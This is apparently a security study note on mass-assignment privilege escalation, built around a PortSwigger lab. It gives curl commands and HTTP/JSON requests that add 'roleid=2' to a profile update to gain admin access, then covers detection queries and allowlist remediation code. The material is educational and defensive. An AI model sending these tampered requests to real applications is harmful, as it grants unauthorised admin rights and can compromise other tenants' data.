# User role can be modified in user profile

The role lives server-side and is read correctly — but the profile-update endpoint binds every field in the request body onto the user model, so the user can write to a column the form never showed them.

> [!warning] Authorised use only
> This request permanently changes a role in the application's database. That is a write, not a read, and it is not self-reversing — the account remains an administrator until someone undoes it. Test on accounts you created, and agree beforehand whether self-promotion is acceptable evidence; in many engagements it is not.

---

## Overview

This is **mass assignment** (also called *autobinding* or *object injection*), and it is the sibling of [[User-role-controlled-by-request-parameter]] with the trust boundary in a different place. There, the role was stored client-side and simply believed. Here the storage is correct and the authorisation read is correct — the defect is that the *write path* to that storage is open to the user.

```http
POST /my-account/change-email HTTP/1.1

email=wiener@normal-user.net&roleid=2
```

The form posts one field. The framework binds two, because it maps request keys onto model attributes by name and nobody restricted which names are eligible.

Classification: vertical privilege escalation via [CWE-915](https://cwe.mitre.org/data/definitions/915.html) *Improperly Controlled Modification of Dynamically-Determined Object Attributes* — the precise name for mass assignment. It appears in the **OWASP API Security Top 10** as part of **API3:2023 Broken Object Property Level Authorization**, which is the framing most likely to come up in modern API work.

---

## How It Works

### The convenience feature that is the vulnerability

Every major framework offers one-line binding of request data to a model, because writing field-by-field assignment is tedious:

```ruby
# Rails — binds whatever the params hash contains.
@user.update(params[:user])

# Laravel
$user->fill($request->all())->save();

# Spring — @ModelAttribute binds by property name
public String update(@ModelAttribute User user) { repo.save(user); }
```

Each is correct for the fields the developer had in mind and catastrophic for the ones they did not. The model has `role_id`, `is_admin`, `email_verified`, `credit_balance`, `tenant_id` — and the binder does not know that some of those are security-relevant while others are not.

### Why the parameter name is discoverable

The attacker needs to know the field is called `roleid`. In practice that is rarely a guess:

- **The response tells you.** Many applications return the updated object, listing every attribute — `{"username":"wiener","email":"...","roleid":1}`. The read side documents the write side.
- **A privileged UI exists.** The admin user-edit form posts `roleid` legitimately. Capture it once as an administrator and you know the name.
- **The API is self-describing.** OpenAPI/Swagger documents, GraphQL introspection, and JSON:API schemas enumerate the model's attributes.
- **The framework is conventional.** `role_id`, `is_admin`, `admin`, `user_type`, `level`, `group_id` cover most real applications.
- **Source is available.** Open-source, decompiled, or a leaked source map exposes the model definition directly.

### Blocklists fail; allowlists hold

The instinctive fix after this finding is to reject `roleid` on this endpoint. That is a blocklist, and it fails on the next model attribute anyone adds — silently, because nothing tests for a field that did not exist when the rule was written.

---

## Finding It

**1. Update a profile normally and read the response.** If it echoes the object, you have the attribute list. Note anything that looks security-relevant.

**2. Discover the model's fields.** Compare the *read* payload with the *write* payload — attributes present in `GET /api/me` but absent from the update form are exactly the candidates. Add the framework-conventional names above.

**3. Add one field at a time to the update request.** One at a time matters: if you add five and the role changes, you do not know which one did it, and some frameworks reject the whole request on an unknown field.

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$SESSION" \
  -d 'email=wiener@normal-user.net&roleid=2' \
  https://target.example.com/my-account/change-email
```

**4. Verify the side effect, not the status code.** A `200` proves the request was accepted, not that the binding took. Re-read the profile, or simply request the privileged route:

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -H "Cookie: session=$SESSION" https://target.example.com/admin
```

**5. Match the content type the endpoint expects.** A JSON endpoint may ignore form-encoded extras and bind nested JSON happily — try `{"email":"...","roleid":2}` and the nested form `{"user":{"roleid":2}}`.

**6. Look beyond role.** The same binder reaches `credit_balance`, `email_verified`, `subscription_tier`, `tenant_id` and `id` itself. Overwriting `tenant_id` in a multi-tenant application moves your account into another customer's organisation, which is usually worse than becoming an admin in your own.

> [!tip] Registration is the higher-yield endpoint
> Signup binds a brand-new object, is frequently written before the authorisation model exists, and is reachable unauthenticated. Test `POST /register` with `roleid=2` before spending time on profile updates.

---

## Exploitation

### Lab walkthrough — PortSwigger `user-role-can-be-modified-in-user-profile`

**Credentials:** `wiener:peter` — **Goal:** access the admin panel and delete `carlos`.

1. Log in as `wiener` and open **My account**.
2. Update the email address with the proxy intercepting. The request is JSON:

   ```http
   POST /my-account/change-email HTTP/1.1
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Content-Type: application/json

   {"email":"wiener@normal-user.net"}
   ```

3. The response returns the updated user object — and it includes a `roleid` field. That is the disclosure that makes the next step possible:

   ```json
   {"username":"wiener","email":"wiener@normal-user.net","apikey":"REDACTED","roleid":1}
   ```

4. Send the request to Repeater and add `roleid` to the body, using the administrator's value:

   ```http
   POST /my-account/change-email HTTP/1.1
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   Content-Type: application/json

   {"email":"wiener@normal-user.net","roleid":2}
   ```

   `roleid=1` is a normal user; `roleid=2` is an administrator.

5. The response confirms `"roleid":2`. Navigate to `/admin` — the panel now renders.
6. Delete `carlos` to solve the lab.

Lab: <https://portswigger.net/web-security/access-control/lab-user-role-can-be-modified-in-user-profile>

---

## Impact

- **Self-service vertical escalation**, available to every registered user with no chain and no special tooling.
- **Persistent.** Unlike a bypass that must be repeated per request, the role change is written to the database and survives logout, password change and session expiry.
- **Broader than role.** The same defect reaches balances, verification flags, quotas and tenancy — and `tenant_id` in particular converts an account into a cross-tenant compromise.
- **Difficult to unwind.** Determining which accounts were altered requires audit history on the affected columns, which is frequently absent precisely because nobody expected users to write to them.

---

## Detection

This is a **write**, which makes it more detectable than the read-only flaws in this module — the evidence is durable and lives in the database rather than only in traffic.

- **Role changes not originating from an administrative route — the decisive rule.** Legitimate promotions come from admin user-management endpoints. A `role_id` transition recorded against `/my-account/change-email` is illegitimate by construction, regardless of the response status. This requires logging the route alongside the column change, which is the one piece of instrumentation to add first.
- **Self-promotion.** Any privileged mutation where actor and target are the same principal and the actor did not already hold the role. There is no benign version of a user granting themselves an administrative role.
- **Unexpected parameters on a known endpoint.** The application knows which fields each endpoint accepts. A request body carrying keys outside that set is anomalous, and on first-party clients it is close to noise-free. Log rejected and *ignored* extra fields rather than discarding them silently — an endpoint that safely ignores `roleid` is still telling you someone tried.
- **Database-layer invariants.** Reconcile the role table against the administrative audit log on a schedule: any account holding a privileged role with no corresponding grant record is either this attack or a broken process, and both need attention.

```sql
-- Privileged accounts with no administrative grant behind them.
SELECT u.id, u.username, u.role_id
  FROM users u
  LEFT JOIN admin_audit a
    ON a.target_user = u.id AND a.action = 'role.grant'
 WHERE u.role_id >= 2 AND a.id IS NULL;
```

> [!note]
> **Why traffic-only monitoring misses it.** The request is a normal, authenticated `POST` to an endpoint the user is entitled to call, with a valid body. Nothing in the HTTP layer is anomalous unless you are inspecting the field set. The durable signal is the state change, so instrument the model, not the request.

---

## Remediation

### 1. Bind through an explicit allowlist — the primary fix

Never pass the raw request into the model. Enumerate the fields this endpoint may write, and let nothing else through. Every framework provides the mechanism:

```ruby
# Rails — strong parameters
params.require(:user).permit(:email, :display_name)
```

```php
// Laravel — validated subset, not $request->all()
$user->fill($request->only(['email', 'display_name']))->save();
```

```java
// Spring — bind to a purpose-built DTO with only the writable fields
public record UpdateProfileRequest(String email, String displayName) {}
```

The DTO approach is the most robust, because a field that does not exist on the object cannot be bound however the binder behaves.

### 2. Separate privilege changes from profile changes

Role management gets its own endpoint, its own policy requiring an administrative principal, and its own audit record. A profile-update route should have no code path that can write a role under any circumstances.

### 3. Authorise per property, not just per object

"May this principal edit this user?" is not sufficient — a user may edit themselves. The question is "may this principal edit *this field* of this user?" This is what OWASP API3:2023 is naming, and it is the model that generalises beyond role.

### 4. Do not echo attributes you do not intend to expose

The lab is solvable because the response listed `roleid`. An output allowlist on the serialiser closes the discovery path and is worth doing independently of the binding fix.

### 5. Audit every privileged column

Record old value, new value, actor and route on any change to role, entitlement, balance or tenancy. This is what makes both the detection rules above and post-incident scoping possible.

### 6. Test the negative case in CI

For each update endpoint, submit every privileged field as a low-privileged user and assert the stored value is unchanged. Assert on the *database state*, not the response code — an endpoint returning `200` while silently ignoring the field is correct, and a test on status alone cannot tell that from a successful write.

---

## References

- [PortSwigger Web Security Academy — User role can be modified in user profile](https://portswigger.net/web-security/access-control/lab-user-role-can-be-modified-in-user-profile)
- [OWASP API Security Top 10 — API3:2023 Broken Object Property Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa3-broken-object-property-level-authorization/)
- [OWASP Cheat Sheet — Mass Assignment](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)
- [OWASP WSTG — 4.5.3 Testing for Privilege Escalation (WSTG-ATHZ-03)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/03-Testing_for_Privilege_Escalation)
- [CWE-915 — Improperly Controlled Modification of Dynamically-Determined Object Attributes](https://cwe.mitre.org/data/definitions/915.html)
- [Rails Guides — Strong Parameters](https://guides.rubyonrails.org/action_controller_overview.html#strong-parameters)

---

## Related

- [[User-role-controlled-by-request-parameter]] — the sibling: role stored client-side rather than writable server-side.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the parent model and the parameter-tampering shape.
- [[Insecure-Direct-Object-References(IDOR)]] — object-level authorisation, of which this is the property-level counterpart.
- [[Unprotected-Admin-Functionality]] — where the escalated role is spent.
- [[Multi-step-process-with-no-access-control-on-one-step]] — related authorisation-logic flaw in a workflow.
- [[Business-Logic-Flaw-Taxonomy]] — where trust-boundary errors of this kind sit among logic flaws.
